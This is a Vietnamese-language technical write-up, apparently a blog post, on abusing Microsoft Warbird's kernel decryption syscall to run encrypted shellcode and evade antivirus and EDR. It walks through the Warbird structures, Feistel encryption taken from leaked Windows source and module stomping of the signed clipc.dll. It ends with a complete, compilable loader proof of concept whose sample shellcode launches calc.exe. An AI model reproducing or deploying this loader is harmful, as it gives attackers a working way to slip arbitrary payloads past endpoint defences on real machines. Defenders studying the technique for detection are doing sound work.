# 1. Tổng quan về Microsoft Warbird & Warbird Shellcode
Microsoft Warbird là 1 framework bảo vệ và làm rối mã(obfuscation) được microsoft phát triển và sử dụng từ năm 2012(https://thisiscybersec.wordpress.com/2014/10/15/warbird-operation/). Warbird hoạt động ở kernel-level để bảo vệ mã trong thời gian chạy. Công nghệ này mã hóa các đoạn mã nhạy cảm bằng thuật toán Feistel và thực hiện giải mã, cấp phát bộ nhớ thực thi trực tiếp tại tầng nhân trước khi trả quyền điều khiển cho tiến trình người dùng. Quá trình này giúp mã vẫn hoạt động ngay cả khi tiến trình bị hạn chế quyền tự cấp phát bộ nhớ.
Kỹ thuật `Warbird Shellcode` là phương pháp sẽ sử dụng các hàm undocumented API  để giải mã, cấp phát bộ nhớ và khởi chạy shellcode để né AV, EDR,...
## Cơ chế Runtime Code Protection & Sự chuyển dịch xuống Kernel
- Ban đầu, Warbird sử dụng giải mã và thực thi trong usermode.  Về sau, để chặn các kỹ thuật khai thác lỗ hổng bộ nhớ (như ROP chain), Microsoft áp dụng cơ chế ACG cho một số tiến trình quan trọng . ACG cấm tuyệt đối tiến trình user-mode tự cấp phát vùng nhớ mới có quyền thực thi hoặc sửa đổi trang mã hiện có. Điều này vô tình làm hỏng luôn tính năng giải mã động của Warbird.
- Để Warbird tiếp tục hoạt động trên các tiến trình bị khóa bởi ACG, Microsoft chuyển toàn bộ quy trình giải mã và cấp phát bộ nhớ vào trong kernel. Khi cần chạy đoạn mã được bảo vệ, tiến trình user-mode gọi API xuống kernel; kernel sẽ giải mã dữ liệu và cấp phát trực tiếp vùng nhớ thực thi trong heap của tiến trình đó. Việc Microsoft cung cấp API/syscall ở tầng kernel cho phép giải mã và tạo vùng nhớ thực thi cho user-mode vô tình tạo ra một cách để thực thi shellcode.
 
Cơ chế hoạt động của kỹ thuật:
- Mã hóa shellcode: Sử dụng thuật toán mã hóa đối xứng Feistel (lấy từ phần mã nguồn Warbird bị rò rỉ) để mã hóa đoạn shellcode.
- Giả mạo tệp hệ thống (Module Stomping): Windows kernel chỉ cho phép Warbird thực thi mã nằm bên trong vùng nhớ của một tệp nhị phân có chữ ký số hợp lệ của Microsoft (đạt mức `ImageSigningLevel` là 12). Do đó, loader sẽ tải một tệp DLL sạch của Windows (ví dụ: `clipc.dll`) vào tiến trình, sau đó ghi đè shellcode đã mã hóa cùng cấu trúc dữ liệu điều khiển (`HEAP_EXECUTE_CALL_ARGUMENT`) vào vùng nhớ của DLL này.
- Gọi API của Warbird: Gọi hàm `NtQuerySystemInformation` với tham số lớp thông tin là `SystemCodeFlowTransition` (mã 0xB9) và thao tác `WbOperationHeapExecuteCall`.
- Giải mã và thực thi tại Kernel: Windows kernel tiếp nhận yêu cầu, xác thực mã băm SHA-256, tự động giải mã shellcode, cấp phát vùng nhớ heap có quyền thực thi và chuyển hướng luồng chạy trực tiếp vào đó.

![image](https://hackmd.io/_uploads/r1TZoO2kml.png)

# 2. Phân tích kỹ thuật chi tiết
## 2.1  Mã hóa Feistel
- Warbid sử dụng mã hóa Feistel custom  và không được ghi chép bởi Microsoft. Để kernel có thể giải mã và thực thi shellcode thông qua syscall `NtQuerySystemInformation (SystemCodeFlowTransition)`, shellcode đầu vào bắt buộc phải được mã hóa bằng đúng thuật toán và cấu trúc tham số (round data, key, checksum) của Warbird.
- Tuy nhiên ta có thể dùng mã nguồn Windows bị rò rỉ từ năm 2017 : https://github.com/br4ndn/warbird-example, Mã nguồn này chứa sẵn mã cài đặt gốc của `WarbirdCrypto::CCipherFeistel64` , cho phép mã hóa shellcode chuẩn warbird.
## 2.2 Warbird Syscall
Để có thể giải mã và cấp phát, chạy shellcode từ kernel, ta cần phải gọi `NtQuerySystemInformation` syscall với tham số `SystemInformationClass`  = `SystemCodeFlowTransition (0xB9)`, nhờ có mã nguồn bị leak ta có thể thấy dữ liệu truyền từ `user-mode` xuống `kernel` thông qua buffer của `NtQuerySystemInformation` tuân theo struct sau:
```cpp=
typedef struct _WB_OPERATION {
    WarbirdRuntime::WbOperationType OperationType; // Loại thao tác yêu cầu kernel thực hiện
    union {
        // ... Các con trỏ tham số cho những operation khác
        PHEAP_EXECUTE_CALL_ARGUMENT pHeapExecuteCallArgument; // Dùng cho thực thi shellcode
        // ...
    };
    NTSTATUS* Result; // Con trỏ nhận mã trạng thái trả về từ kernel
} WB_OPERATION, * PWB_OPERATION;

```
Trường `OperationType` nhận một trong các giá trị của enum `WbOperationType` để báo cho hàm `WbDispatchOperation` trong kernel biết cần xử lý tác vụ gì:
```cpp=
typedef enum {
    WbOperationNone,                             // 0: Không thực hiện gì (No-op)
    WbOperationDecryptEncryptionSegment,         // 1: Giải mã phân đoạn dữ liệu
    WbOperationReEncryptEncryptionSegment,       // 2: Mã hóa lại phân đoạn dữ liệu
    WbOperationHeapExecuteCall,                  // 3: Giải mã, cấp phát heap thực thi và nhảy tới code (Dùng cho shellcode)
    WbOperationHeapExecuteReturn,                // 4: Trả về sau khi thực thi trên heap
    WbOperationHeapExecuteUnconditionalBranch,   // 5: Nhảy không điều kiện
    WbOperationHeapExecuteConditionalBranch,     // 6: Nhảy có điều kiện
    WbOperationProcessEnd,                       // 7: Kết thúc tiến trình
    WbOperationProcessStartup,                   // 8: Khởi tạo tiến trình
} WbOperationType;

```
Ta sẽ sử dụng `WbOperationHeapExecuteCall` để giải mã và thực thi shellcode 
Cấu trúc:
```cpp=
typedef struct _HEAP_EXECUTE_CALL_ARGUMENT {
    uint8_t ucHash[0x20];
    uint32_t ulStructSize;
    uint32_t ulZero;
    uint32_t ulParametersRva;
    uint32_t ulCheckStackSize;
    uint32_t ulChecksum : CHECKSUM_BIT_COUNT;
    uint32_t ulWrapperChecksum : CHECKSUM_BIT_COUNT;
    uint32_t ulRva : RVA_BIT_COUNT;
    uint32_t ulSize : FUNCTION_SIZE_BIT_COUNT;
    uint32_t ulWrapperRva : RVA_BIT_COUNT;
    uint32_t ulWrapperSize : FUNCTION_SIZE_BIT_COUNT;
    uint64_t ullKey;
    WarbirdRuntime::FEISTEL64_ROUND_DATA RoundData[NUMBER_FEISTEL64_ROUNDS];
} HEAP_EXECUTE_CALL_ARGUMENT, * PHEAP_EXECUTE_CALL_ARGUMENT;
```
Các trường chính:
- `ucHash[0x20]` (32 bytes): Đây là trường quan trọng nhất về mặt bảo mật. Nó chứa mã băm SHA-256 tính toán trên toàn bộ dữ liệu của cấu trúc tính từ sau trường ucHash cho đến hết. Nếu bất kỳ byte nào của RVA, kích thước, khóa hay dữ liệu mã hóa bị chỉnh sửa, Kernel sẽ phát hiện sai lệch hash và từ chối thực thi ngay lập tức.
- `ulStructSize` (4 bytes): Xác định tổng kích thước thực tế của toàn bộ cấu trúc (bao gồm cả mảng `RoundData` có độ dài thay đổi ở cuối). Kernel dùng giá trị này để đọc đúng phạm vi bộ nhớ từ `user-mode` và tính toán lại `ucHash`.
- `ulRva` : trỏ tới địa chỉ shellcode encrypt
- `ulSize` :  Kernel dựa vào thông số này để cấp phát một vùng nhớ tương ứng trên Heap với quyền thực thi.
- `ulParametersRva` :  Con trỏ RVA trỏ đến vùng dữ liệu chứa các tham số đầu vào sẽ được truyền cho hàm sau khi giải mã xong.
- `ullKey` : Key của Feistel64
- `RoundData[]` : • Mảng chứa các cấu trúc FEISTEL64_ROUND_DATA (thường gồm 8 hoặc 16 vòng lặp tùy phiên bản), lưu trữ các khóa con (subkeys) và hằng số hoán vị cho từng vòng của thuật toán Feistel.

## 2.3 Quy trình khai thác
Để gọi syscall thuộc warbird , windows yêu cầu struct `HEAP_EXECUTE_CALL_ARGUMENT` phải nằm trong vùng nhớ được đánh dấu `ImageSigningLevel = 12`, cơ chế này được bypass khá dễ dàng bằng cách nạp 1 tệp dll có chữ kí của microsoft vào tiền trình, sau đó sử dụng `VirtualProtect(RW)` , `memcpy` để thay đổi nội dung trong tệp dll bằng struct `HEAP_EXECUTE_CALL_ARGUMENT`, ta sẽ đưa shellcode đã encrypt vào đây nhờ đó mà kernel sẽ giải mã shellcode , sau khi đặt dữ liệu vào đây, ta sẽ gọi `VirtualProtect(RX)` để cấp phát quyền thực thi , khi đó vùng này có thể gọi syscall của Warbird.
### Chuẩn bị và mã hóa shellcode
Đầu tiên ta cần chuẩn bị shellcode đã bị encrypt bằng fiestel
```cpp=
BYTE shellcode[] = { ...};
BYTE encrypted[sizeof(shellcode)];
auto cipher = WarbirdCrypto::CCipherFeistel64::CreateRandom();
WarbirdCrypto::CChecksum checksum;
WarbirdCrypto::CKey key { .u64 = 0xdeadbeefcafeaffe };
cipher->Encrypt((BYTE*) shellcode, (BYTE*) encrypted, sizeof(shellcode), key, 0xf0, &checksum);
```
Do các tệp `.inl` gốc được thiết kế để biên dịch nội bộ bên trong namespace `WarbirdRuntime` và thiếu các chỉ thị `#include` độc lập, cần bổ sung một số khai báo tiền xử lý trước khi nạp `WarbirdCiphers.inl`:
```cpp=
#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <memory>
#include <set>
#include <sstream>
#include <cstring>

// Enable cipher generation
#define WARBIRD_CRYPTO_ENABLE_CREATE_RANDOM

// Warbird source files
#include "K:/MEOMEO/VCS/warbird-example-main/WarbirdCUtil.inl"
#include "K:/MEOMEO/VCS/warbird-example-main/WarbirdRandom.inl"

#define Random WarbirdRuntime::g_Rand.Random
#include "K:/MEOMEO/VCS/warbird-example-main/WarbirdCiphers.inl"
#undef Random
```
### Cấu trúc heap
Để load shellcode ta cần struct `HEAP_EXECUTE_CALL_ARGUMENT `:
```cpp=
HEAP_EXECUTE_CALL_ARGUMENT params{
.ucHash = { }, // We'll leave this empty for now
.ulStructSize = sizeof(HEAP_EXECUTE_CALL_ARGUMENT),
.ulZero = 0,
.ulParametersRva = 0,
.ulCheckStackSize = 0,
.ulChecksum = 0,
.ulWrapperChecksum = 0,
.ulRva = sizeof(HEAP_EXECUTE_CALL_ARGUMENT), // shellcode starts right after the struct
.ulSize = static_cast<uint32_t>(sizeof(shellcode)),
.ulWrapperRva = 0,
.ulWrapperSize = 0,
.ullKey = key.u64,
.RoundData = { }
};
// Copy over the round configuration
memcpy(params.RoundData, cipher->m_Rounds, sizeof(cipher->m_Rounds));
// Lastly, calculate the hash of the struct
picosha2::hash256(
       reinterpret_cast<uint8_t*>(&params.ulStructSize), // Start after the hash field
       reinterpret_cast<uint8_t*>(&params + 1), // Up to the end of the struct
       reinterpret_cast<uint8_t*>(&params.ucHash), // Store the hash here
       reinterpret_cast<uint8_t*>(&params.ulStructSize) // End of the hash field
);
```
Thi triển `sha256` ở đây https://github.com/okdshin/PicoSHA2.
### Thực thi
Sau khi đã chuẩn bị xong , ta sẽ load Microsoft-signed DLL vào tiến trình , thay đổi 1 phần `.text` bằng `HEAP_EXECUTE_CALL_ARGUMENT` và shellcode encrypt, cấp quyền RX.
```cpp=
HMODULE clipc = LoadLibraryA("clipc.dll"); // Microsoft-signed DLL
if (clipc == NULL) return 1;
DWORD old;
VirtualProtect(clipc, sizeof(params) + sizeof(encrypted), PAGE_READWRITE, &old);
memcpy(clipc, &params, sizeof(params));
memcpy((uint8_t*)clipc + sizeof(params), &encrypted, sizeof(encrypted));
VirtualProtect(clipc, sizeof(params) + sizeof(encrypted), PAGE_EXECUTE_READ, &old);
NTSTATUS result = 0;
WB_OPERATION request{
       .OperationType = WarbirdRuntime::WbOperationHeapExecuteCall,
       .pHeapExecuteCallArgument = (PHEAP_EXECUTE_CALL_ARGUMENT)clipc,
       .Result = &result
};
NTSTATUS status = NtQuerySystemInformation(SystemCodeFlowTransition, &request, sizeof(request), nullptr);
```


Sau đó Kernel sẽ tiến hành giải mã shellcode, cấp phát bộ nhớ rồi thực thi shellcode.
### Hạn chế 
- Giới hạn kích thước Payload (64 KiB(0x10000 bytes)). API nội bộ của Warbird (`WbOperationHeapExecuteCall`) được thiết kế chỉ để bảo vệ các khối mã nhỏ thay vì toàn bộ payload lớn, do đó nếu muốn triển khai các payload phức tạp sẽ cần cơ chế liên kết giữa chúng.
-  Do phải dùng Dll được microsoft kí nên ta sẽ phải sử dụng `Module Stomping` (ghi đè lên phân đoạn `.text` của một DLL hợp lệ do Microsoft ký sẵn). Thêm vào đó là gọi các API `VirtualProtect` sẽ khiến EDR nghi ngờ
-  Lỗi chia cho 0 trong Kernel. Theo nghiên cứu từ cirosec, cơ chế giải mã của Warbird tồn tại một lỗi tính toán ở tầng nhân: nếu kích thước payload (ulSize) rơi vào khoảng từ 0xffb1 đến 0xfff0 bytes, hệ thống sẽ gặp lỗi chia cho 0 (divide-by-zero) và lập tức gây BSOD cho máy mục tiêu.
### Full code và POC
```cpp=
#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <memory>
#include <set>
#include <sstream>
#include <cstring>

// Enable cipher generation
#define WARBIRD_CRYPTO_ENABLE_CREATE_RANDOM

// Warbird source files
#include "K:/MEOMEO/Warbird/warbird-example-main/WarbirdCUtil.inl"
#include "K:/MEOMEO/Warbird/warbird-example-main/WarbirdRandom.inl"

#define Random WarbirdRuntime::g_Rand.Random
#include "K:/MEOMEO/Warbird/warbird-example-main/WarbirdCiphers.inl"
#undef Random
#include "K:/MEOMEO/Loader.cpp/warbird-demos/Loader/picosha2.h"
#pragma comment(lib, "ntdll.lib")
typedef struct _HEAP_EXECUTE_CALL_ARGUMENT {
    uint8_t  ucHash[0x20];
    uint32_t ulStructSize, ulZero, ulParametersRva, ulCheckStackSize;
    uint32_t ulChecksum : CHECKSUM_BIT_COUNT;
    uint32_t ulWrapperChecksum : CHECKSUM_BIT_COUNT;
    uint32_t ulRva : RVA_BIT_COUNT;
    uint32_t ulSize : FUNCTION_SIZE_BIT_COUNT;
    uint32_t ulWrapperRva : RVA_BIT_COUNT;
    uint32_t ulWrapperSize : FUNCTION_SIZE_BIT_COUNT;
    uint64_t ullKey;
    WarbirdRuntime::FEISTEL64_ROUND_DATA RoundData[NUMBER_FEISTEL64_ROUNDS];
} HEAP_EXECUTE_CALL_ARGUMENT, * PHEAP_EXECUTE_CALL_ARGUMENT;

typedef struct _WB_OPERATION {
    WarbirdRuntime::WbOperationType OperationType;
    union { PHEAP_EXECUTE_CALL_ARGUMENT pHeapExecuteCallArgument; };
    NTSTATUS* Result;
} WB_OPERATION, * PWB_OPERATION;

static_assert(sizeof(HEAP_EXECUTE_CALL_ARGUMENT) == 0xF0, "layout");

int main()
{
    // 1. Harmless test data
    BYTE shellcode[] = {
    0x53, 0x55, 0x56, 0x57, 0x41, 0x54, 0x41, 0x55, 0x48, 0x89, 0xe5, 0x48, 0x83, 0xe4, 0xf0, 0x65,
    0x48, 0x8b, 0x04, 0x25, 0x60, 0x00, 0x00, 0x00, 0x48, 0x8b, 0x40, 0x18, 0x4c, 0x8d, 0x48, 0x20,
    0x49, 0x8b, 0x31, 0x4c, 0x39, 0xce, 0x0f, 0x84, 0xf3, 0x00, 0x00, 0x00, 0x0f, 0xb7, 0x4e, 0x48,
    0x85, 0xc9, 0x74, 0x25, 0xd1, 0xe9, 0x48, 0x8b, 0x56, 0x50, 0x31, 0xc0, 0x44, 0x0f, 0xb6, 0x12,
    0x41, 0x83, 0xca, 0x20, 0xc1, 0xc8, 0x0d, 0x44, 0x01, 0xd0, 0x48, 0x83, 0xc2, 0x02, 0xff, 0xc9,
    0x75, 0xea, 0x3d, 0x3f, 0xd6, 0xec, 0x8f, 0x74, 0x05, 0x48, 0x8b, 0x36, 0xeb, 0xc5, 0x4c, 0x8b,
    0x46, 0x20, 0x41, 0x8b, 0x40, 0x3c, 0x45, 0x8b, 0x8c, 0x00, 0x88, 0x00, 0x00, 0x00, 0x45, 0x85,
    0xc9, 0x0f, 0x84, 0xa8, 0x00, 0x00, 0x00, 0x4f, 0x8d, 0x0c, 0x08, 0x41, 0x8b, 0x49, 0x18, 0x45,
    0x8b, 0x51, 0x20, 0x4d, 0x01, 0xc2, 0x45, 0x8b, 0x59, 0x24, 0x4d, 0x01, 0xc3, 0x41, 0x8b, 0x51,
    0x1c, 0x4c, 0x01, 0xc2, 0x31, 0xff, 0x45, 0x31, 0xe4, 0x31, 0xdb, 0x39, 0xcf, 0x73, 0x4d, 0x41,
    0x8b, 0x34, 0xba, 0x4c, 0x01, 0xc6, 0x31, 0xc0, 0x44, 0x0f, 0xb6, 0x0e, 0x45, 0x84, 0xc9, 0x74,
    0x0b, 0xc1, 0xc8, 0x0d, 0x44, 0x01, 0xc8, 0x48, 0xff, 0xc6, 0xeb, 0xec, 0x3d, 0x98, 0xfe, 0x8a,
    0x0e, 0x75, 0x10, 0x41, 0x0f, 0xb7, 0x04, 0x7b, 0x8b, 0x04, 0x82, 0x4c, 0x01, 0xc0, 0x49, 0x89,
    0xc4, 0xeb, 0x15, 0x3d, 0x7e, 0xd8, 0xe2, 0x73, 0x75, 0x0e, 0x41, 0x0f, 0xb7, 0x04, 0x7b, 0x8b,
    0x04, 0x82, 0x4c, 0x01, 0xc0, 0x48, 0x89, 0xc3, 0xff, 0xc7, 0xeb, 0xaf, 0x4d, 0x85, 0xe4, 0x74,
    0x2e, 0x31, 0xc9, 0x51, 0x48, 0xb9, 0x63, 0x61, 0x6c, 0x63, 0x2e, 0x65, 0x78, 0x65, 0x51, 0x48,
    0x89, 0xe1, 0xba, 0x01, 0x00, 0x00, 0x00, 0x48, 0x83, 0xec, 0x20, 0x41, 0xff, 0xd4, 0x48, 0x83,
    0xc4, 0x30, 0x48, 0x85, 0xdb, 0x74, 0x08, 0x31, 0xc9, 0x48, 0x83, 0xec, 0x20, 0xff, 0xd3, 0x48,
    0x89, 0xec, 0x41, 0x5d, 0x41, 0x5c, 0x5f, 0x5e, 0x5d, 0x5b, 0xc3, 0x90, 0x90, 0x90, 0x90, 0x90,
    };


    BYTE encrypted[sizeof(shellcode)] = {};

    // 3. Create a random Warbird Feistel64 cipher
    auto cipher =
        WarbirdCrypto::CCipherFeistel64::CreateRandom();

    // 4. Declare checksum and key
    WarbirdCrypto::CChecksum checksum = 0;
    WarbirdCrypto::CChecksum decryptedChecksum = 0;

    WarbirdCrypto::CKey key{};
    key.u64 = 0xdeadbeefcafeaffeULL;

    // 5. Encrypt
    cipher->Encrypt(
        shellcode,
        encrypted,
        sizeof(shellcode),
        key,
        0xf0,
        &checksum
    );

    HEAP_EXECUTE_CALL_ARGUMENT params{
    .ucHash = { },
    .ulStructSize = sizeof(HEAP_EXECUTE_CALL_ARGUMENT),
    .ulZero = 0,
    .ulParametersRva = 0,
    .ulCheckStackSize = 0,
    .ulChecksum = 0,
    .ulWrapperChecksum = 0,
    .ulRva = sizeof(HEAP_EXECUTE_CALL_ARGUMENT),
    .ulSize = static_cast<uint32_t>(sizeof(shellcode)),
    .ulWrapperRva = 0,
    .ulWrapperSize = 0,
    .ullKey = key.u64,
    .RoundData = { }
    };
    // Copy over the round configuration
    memcpy(params.RoundData, cipher->m_Rounds, sizeof(cipher->m_Rounds));
    // Lastly, calculate the hash of the struct
    picosha2::hash256(
        reinterpret_cast<uint8_t*>(&params.ulStructSize), // Start after the hash field
        reinterpret_cast<uint8_t*>(&params + 1), // Up to the end of the struct
        reinterpret_cast<uint8_t*>(&params.ucHash), // Store the hash here
        reinterpret_cast<uint8_t*>(&params.ulStructSize) // End of the hash field
    );

    HMODULE clipc = LoadLibraryA("clipc.dll"); // Microsoft-signed DLL
    if (clipc == NULL) return 1;

    DWORD old;
    VirtualProtect(clipc, sizeof(params) + sizeof(encrypted), PAGE_READWRITE, &old);

    memcpy(clipc, &params, sizeof(params));
    memcpy((uint8_t*)clipc + sizeof(params), &encrypted, sizeof(encrypted));
    VirtualProtect(clipc, sizeof(params) + sizeof(encrypted), PAGE_EXECUTE_READ, &old);
    NTSTATUS result = 0;
    WB_OPERATION request{
           .OperationType = WarbirdRuntime::WbOperationHeapExecuteCall,
           .pHeapExecuteCallArgument = (PHEAP_EXECUTE_CALL_ARGUMENT)clipc,
           .Result = &result
    };
    NTSTATUS status = NtQuerySystemInformation(SystemCodeFlowTransition, &request, sizeof(request), nullptr);
    return 0;

}
```
{%youtube ndVgoxLivnI %}